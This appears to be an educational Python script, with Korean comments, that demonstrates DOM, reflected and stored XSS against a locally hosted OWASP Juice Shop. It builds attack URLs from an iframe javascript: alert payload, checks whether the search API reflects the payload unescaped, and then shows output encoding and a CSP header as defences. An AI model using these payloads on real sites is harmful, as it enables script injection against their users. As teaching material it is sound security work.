#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
xss_demo.py — OWASP Juice Shop XSS 데모 (DOM / Reflected / Stored)

[목적]
  - XSS 취약점으로 악성 스크립트가 실행되는 원리 시연
  - 출력 인코딩(Output Encoding) + CSP로 막는 방어 데모 비교

[주의]
  - 교육용입니다. 반드시 '본인이 직접 구축한' Juice Shop 환경에서만 실행하세요.

[실행 환경]
  - Juice Shop을 로컬에 띄운 상태(기본 http://localhost:3000)
  - 대상 변경: 환경변수 JUICE_URL 또는 실행 인자
      예) python3 xss_demo.py http://localhost:3000

[참고]
  - DOM/Reflected XSS의 '실제 실행'은 브라우저에서 일어납니다.
    이 스크립트는 (a) 공격 URL/페이로드 생성, (b) 서버 응답에 페이로드가
    '필터링 없이' 되돌아오는지 점검, (c) 방어 데모를 수행합니다.
    최종 실행 확인은 출력된 URL을 브라우저로 직접 열어서 하세요.
"""

import os
import sys
import html
from urllib.parse import quote

try:
    import requests
except ImportError:
    print("[!] requests 모듈이 필요합니다:  pip install requests")
    sys.exit(1)


# ----------------------------------------------------------------------
# 설정
# ----------------------------------------------------------------------
TARGET = (sys.argv[1] if len(sys.argv) > 1 else os.environ.get("JUICE_URL", "http://localhost:3000")).rstrip("/")

# 대표 페이로드: Juice Shop은 Angular SPA라 <script>는 걸러지므로
# iframe + javascript: 스킴을 사용하는 것이 전형적인 PoC 입니다.
PAYLOAD = "<iframe src=\"javascript:alert(`XSS`)\">"


def line(title=""):
    print("\n" + "=" * 70)
    if title:
        print(title)
        print("=" * 70)


def attack_demo():
    line("[1] 공격 시연 — XSS 유형별 PoC")

    # --- DOM XSS : 검색창(q 파라미터) ---
    print("""
  [DOM XSS] — 검색 기능 (#/search?q=)
    원리: 서버를 거치지 않고, 클라이언트(JS)가 URL의 검색어를 DOM에
          그대로 삽입하면서 페이로드가 실행됨.
""")
    dom_url = f"{TARGET}/#/search?q={quote(PAYLOAD)}"
    print(f"    페이로드 : {PAYLOAD}")
    print(f"    공격 URL : {dom_url}")
    print("    확인 방법: 위 URL을 브라우저로 열면 alert 창이 뜸.")

    # --- Reflected XSS : 주문 추적(id 파라미터) ---
    print("""
  [Reflected XSS] — 주문 추적 (#/track-result?id=)
    원리: 서버가 요청의 입력값을 응답에 '즉시' 되돌려주며, 이 값이
          이스케이프 없이 페이지에 반영되면 스크립트가 실행됨.
""")
    ref_url = f"{TARGET}/#/track-result?id={quote(PAYLOAD)}"
    print(f"    공격 URL : {ref_url}")

    # --- 서버 응답에 페이로드가 '필터링 없이' 반영되는지 점검 (reflected 탐지 기법) ---
    print("\n  [탐지] 검색 API 응답에 페이로드가 원형 그대로 반영되는지 확인:")
    api_url = f"{TARGET}/rest/products/search?q={quote(PAYLOAD)}"
    print(f"    요청 URL : GET {api_url}")
    try:
        r = requests.get(api_url, timeout=10)
        print(f"    응답 상태 : {r.status_code}")
        if PAYLOAD in r.text:
            print("    >> ⚠ 응답 본문에 페이로드가 '원형 그대로' 포함됨 → 인코딩 미흡 신호")
        else:
            print("    >> 응답 본문에서 원형 페이로드는 미검출(이스케이프/JSON 인코딩되었을 수 있음).")
            print("       DOM XSS는 클라이언트에서 실행되므로 브라우저로 최종 확인하세요.")
    except requests.exceptions.RequestException as e:
        print(f"    [!] 연결 실패: {e}")
        print(f"    [!] Juice Shop이 {TARGET} 에서 실행 중인지 확인하세요.")

    # --- Stored XSS 안내 ---
    print("""
  [Stored XSS] — 저장형 (예: 상품 후기/피드백 등)
    원리: 공격 페이로드가 서버 DB에 '저장'되어, 해당 데이터를 조회하는
          모든 사용자 브라우저에서 실행됨(가장 영향 범위가 큼).
    * 저장형은 보통 로그인/권한이 필요하므로, 데모 시 환경과 계정을
      갖춘 뒤 후기 입력란 등에 동일 페이로드를 넣어 재현하세요.
""")


def defense_demo():
    """
    서버 없이 동작하는 방어 데모.
    동일한 페이로드를 (1) 인코딩 없이 HTML에 삽입 vs (2) 출력 인코딩 적용
    했을 때의 결과를 비교하고, CSP 헤더 예시를 제시한다.
    """
    line("[2] 방어 데모 — Output Encoding(출력 인코딩) + CSP")

    user_input = PAYLOAD
    print(f"\n  사용자 입력(악성): {user_input}")

    # (1) 취약: 입력을 그대로 HTML에 삽입 → 브라우저가 태그로 해석
    vulnerable_html = f"<div>검색어: {user_input}</div>"
    print("\n  [취약] 인코딩 없이 그대로 출력:")
    print(f"      {vulnerable_html}")
    print("      >> ⚠ 브라우저가 <iframe>을 '태그'로 해석 → 스크립트 실행 가능")

    # (2) 안전: 출력 인코딩 → 특수문자를 엔티티로 변환, 데이터로만 표시
    encoded = html.escape(user_input)
    safe_html = f"<div>검색어: {encoded}</div>"
    print("\n  [안전] 출력 인코딩(html.escape) 적용:")
    print(f"      {safe_html}")
    print("      >> ✅ < > \" 등이 &lt; &gt; &quot; 로 변환 → '문자'로 표시되어 실행 안 됨")

    # CSP 예시
    print("""
  [추가 방어] Content-Security-Policy(CSP) 헤더 예시:
      Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'
    → 인라인 스크립트/외부 악성 스크립트 실행을 브라우저 차원에서 차단.

  [핵심]
    - 취약: 사용자 입력이 '코드(HTML/JS)'로 해석됨.
    - 방어: 출력 맥락(HTML/속성/JS/URL)에 맞는 인코딩으로 '데이터'로만 처리.
    - 보완: CSP, HttpOnly 쿠키, 입력 검증(허용목록), 신뢰 라이브러리의 자동 이스케이프 사용.
""")


def main():
    print("#" * 70)
    print("# OWASP Juice Shop — XSS 데모 (DOM / Reflected / Stored)")
    print(f"# 대상: {TARGET}")
    print("#" * 70)
    attack_demo()
    defense_demo()
    line("데모 종료")


if __name__ == "__main__":
    main()
